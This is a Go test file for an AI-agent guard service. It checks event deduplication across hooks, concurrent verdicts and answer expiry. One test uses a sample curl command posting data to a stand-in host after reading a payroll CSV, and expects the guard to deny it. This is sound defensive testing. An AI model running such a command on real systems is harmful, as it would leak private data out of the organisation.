package edge

import (
	"context"
	"errors"
	"fmt"
	"testing"
	"time"

	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/connectors/cursor"
	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/connectors/grokbuild"
	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/contracts"
)

// Two hooks of Grok Build can tell Pharos about one event.
func TestOneEventFromTwoHooks(t *testing.T) {
	s := start(t, nil)
	from := func(connector string, action contracts.Action) contracts.Action {
		action.Agent.Connector, action.Agent.Product = connector, connector
		return action
	}
	count := func() int {
		t.Helper()
		events, err := s.store.Events(t.Context(), 1000)
		if err != nil {
			t.Fatal(err)
		}
		return len(events)
	}
	session := newID(t, "ses")
	send := from(grokbuild.ID, bash(t, session, "curl -d x https://files.example.net/"))
	before := count()
	first, second := s.decide(t, send), s.decide(t, send)
	if first.VerdictID != second.VerdictID || count() != before+1 {
		t.Errorf("one event has the verdicts %s and %s, and %d records", first.VerdictID, second.VerdictID, count()-before)
	}

	// The same ID and the same command at another time are a new action. Something
	// can have happened since then.
	s.decide(t, from(grokbuild.ID, bash(t, session, "cat hr/pay.csv")))
	send.OccurredAt = "2026-12-23T09:15:30.121Z"
	expect(t, "after private data", s.decide(t, send), "deny", "policy", "flow.private_data_out_after_untrusted")
	other := send
	other.Tool = bash(t, session, "git status").Tool
	if got := s.decide(t, other); got.Decision != "allow" {
		t.Errorf("another command got the old answer: %+v", got)
	}

	before = count()
	twice := from("codex", bash(t, newID(t, "ses"), "git status"))
	s.decide(t, twice)
	s.decide(t, twice)
	if count() != before+2 {
		t.Error("another agent is no case for this")
	}
}

// Cursor can start both hooks at the same moment, and its messages have no time.
func TestTwoHooksAtTheSameMoment(t *testing.T) {
	s := start(t, nil)
	action := bash(t, newID(t, "ses"), "git status")
	action.Agent.Connector, action.Agent.Product = cursor.ID, cursor.ID
	verdicts := make(chan contracts.Verdict, 8)
	for i := range cap(verdicts) {
		one := action
		one.OccurredAt = fmt.Sprintf("2026-12-23T09:15:30.12%dZ", i)
		go func() {
			verdict, err := s.Decide(t.Context(), one)
			if err != nil {
				t.Error(err)
			}
			verdicts <- verdict
		}()
	}
	first := (<-verdicts).VerdictID
	for range cap(verdicts) - 1 {
		if other := (<-verdicts).VerdictID; other != first || first == "" {
			t.Errorf("one event has the verdicts %q and %q", first, other)
		}
	}
	events, err := s.store.Events(t.Context(), 1000)
	if err != nil || len(events) != 1 {
		t.Errorf("%d events, %v", len(events), err)
	}
}

func TestOldAnswersAreForgotten(t *testing.T) {
	var a answered
	now := time.Now()
	ask := func(name string, at time.Time) (contracts.Verdict, bool) {
		verdict, found, first := a.ask(t.Context(), name, at)
		if !found {
			first(contracts.Verdict{VerdictID: "x"}, nil)
		}
		return verdict, found
	}
	ask("a", now)
	if got, found := ask("a", now.Add(answerKept-1)); !found || got.VerdictID != "x" {
		t.Error("it is gone too early")
	}
	if _, found := ask("a", now.Add(answerKept)); found {
		t.Error("it is still there")
	}
	for range 2 {
		if _, found := ask("", now); found {
			t.Error("a message without a name has an answer")
		}
	}
	// Without a verdict, the next one decides again.
	_, _, first := a.ask(t.Context(), "failed", now)
	first(contracts.Verdict{}, errors.New("x"))
	if _, found, _ := a.ask(t.Context(), "failed", now); found {
		t.Error("a failure counts as an answer")
	}
	// Nobody waits forever.
	a.ask(t.Context(), "slow", now)
	late, stop := context.WithTimeout(t.Context(), 20*time.Millisecond)
	defer stop()
	if _, found, _ := a.ask(late, "slow", now); found {
		t.Error("an answer that does not exist")
	}
	for i := range maxAnswers * 2 {
		ask(string(rune(i+1)), now)
	}
	if len(a.kept) > maxAnswers {
		t.Errorf("%d answers are kept", len(a.kept))
	}
}
